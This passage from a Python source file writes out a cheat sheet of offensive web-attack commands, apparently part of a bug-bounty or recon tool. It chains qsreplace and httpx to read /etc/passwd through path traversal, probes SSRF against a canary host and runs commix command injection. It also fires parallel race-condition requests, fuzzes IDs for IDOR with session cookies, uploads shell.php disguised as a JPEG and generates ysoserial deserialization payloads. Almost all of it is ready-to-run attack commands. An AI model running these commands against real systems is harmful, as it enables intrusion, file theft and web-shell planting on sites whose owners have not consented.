cat vuln_urls.txt | qsreplace '../../../../../../etc/passwd' | httpx -silent -mc 200 -mr 'root:x:0:0'

## Open redirect
while read u; do curl -s -o /dev/null -w '%{{http_code}} %{{redirect_url}}\\n' "$u"; done < vuln_urls.txt

## SSRF
cat vuln_urls.txt | qsreplace 'http://{CANARY}/' | httpx -silent -fr -mc 200

## CORS
while read u; do curl -s -I -H 'Origin: https://{CANARY}' "$u" | grep -i 'access-control-allow-origin'; done < vuln_urls.txt

## RCE / command injection (commix)
commix --batch --url https://{target}/?cmd=1

## Request smuggling (manual)
python3 smuggler.py -u https://{target}/

## Race condition (parallel, authorized only)
xargs -P 20 -n 1 curl -s -o /dev/null -X POST < vuln_targets.txt

## IDOR (two accounts, replace cookies)
ffuf -u https://{target}/api/FUZZ -w ids.txt -H 'Cookie: sessionA=...' -mc 200

## File upload (manual)
curl -F 'file=@shell.php;type=image/jpeg' https://{target}/upload

## Deserialization (manual, ysoserial)
java -jar ysoserial.jar CommonsCollections6 'id' | base64 -w0
"""
    with open(path, "w", encoding="utf-8") as f:
        f.write(cmds)
    return urls_path
